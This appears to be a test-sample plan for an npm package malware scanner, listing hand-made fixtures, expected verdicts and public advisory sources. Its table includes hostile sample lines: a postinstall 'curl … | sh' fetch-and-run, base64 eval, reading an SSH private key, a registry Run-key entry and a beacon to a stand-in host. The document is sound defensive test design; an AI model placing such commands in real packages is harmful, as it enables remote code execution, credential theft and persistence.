# Sample list

[中文](样本清单.md)

Two rules:

1. **Hand-made samples first** — safe, controllable, and we know exactly what should fire.
2. **Real malicious code never lands on this machine.** Only *published package names* are used, for metadata lookups.

Every sample records: which rule it exercises / expected verdict / where it came from. Generate them with `make_samples.py` (same directory).

---

## A. Hand-made samples (safe, used to measure detection)

| # | Name | What is in it | Rule exercised | Expected |
|---|---|---|---|---|
| A1 | `postinstall-curl` | `scripts.postinstall` = `curl http://45.x.x.x/x.sh \| sh` | install script + suspicious egress | critical |
| A2 | `postinstall-clean` | `postinstall` = `node ./scripts/build.js` (local build) | **must not fire** | clean / review |
| A3 | `eval-base64` | entry contains `eval(Buffer.from('<base64>','base64').toString())` | obfuscation (eval + base64) | review |
| A4 | `read-ssh` | `fs.readFileSync(homedir()+'/.ssh/id_rsa')` | shadow: denied by the permission model | suspicious |
| A5 | `spawn-shell` | `child_process.execSync('whoami')` | shadow: child process denied | suspicious |
| A6 | `write-run-key` | `execSync('reg add HKCU\\...\\Run /v x /d y')` | boundary action: startup entry | review + suspicious |
| A7 | `beacon-dns` | `dns.lookup('evil.example.com')` + `http.get(...)` | shadow: network target recorded | suspicious |
| A8 | `giant-one-line` | one 5000-character minified JS line | very long single line (a hint only) | clean |
| A9 | `hardcoded-ak` | a fake `AKIA…` key in the source | hardcoded credentials | critical |
| A10 | `benign-lib` | pure function (1+2), no I/O | **must not fire** | clean |
| A11 | `benign-with-bin` | has `bin`, prints its version only | report `review` (CLI entry), never critical | review |
| A12 | `delayed-trigger` | `if (Date.now() > X) beacon()` — does not run now | **invisible to stages 1 and 2**; belongs to stage 3 | clean (control) |

Expected values above are **verdicts**, not the internal severities (`critical` / `high` / `medium` / `low`) — the CLI folds those into four verdicts: `critical`→critical, `high`/`medium`→review, `low`→clean.

**A12 is the most important one**: it exists to state the limit of "static + one shadow run" — **time-triggered malice can only be caught by watching for a while**.

---

## B. Published, already-reported packages (metadata only, never installed)

| # | Source | What it is for |
|---|---|---|
| B1 | **OSV.dev** `POST https://api.osv.dev/v1/query` (body: `{package:{name,ecosystem:'npm'},version}`) | known vulnerabilities for a dependency version |
| B2 | **GitHub Advisory Database** (`github.com/advisories`, filter by npm) | same, with GHSA ids |
| B3 | **Socket.dev public malware list** | known typosquatted / poisoned package names |
| B4 | **`event-stream@3.3.6`** (2018, public post-mortem) | the classic "maintainer handed over, one dependency added" attack |
| B5 | **`node-ipc` protestware** (2022) | the "author plants a logic bomb" class |

These are **metadata comparisons only**: we ask "is this name+version on a known-bad list", and **never download or run it**.

---

## C. Real samples (binaries / packed)

**Not touched.** If a case needs one, it goes to a dedicated sandbox service or a disposable VM — and not on this machine.
Reason: once a binary sample actually executes, the chance of escaping a sandbox is not zero. This is a plugin check, not malware analysis.

---

## D. Acceptance: when does a sample count as "covered"

A sample is only valid if all three hold:

1. **The expected verdict is explicit** (critical, or clean);
2. **The reported location is specific** (file, line, rule);
3. **The must-not-fire samples (A2 / A10 / A11 / A12) are never critical** — **if the false-positive rate is bad, the detection rate means nothing.**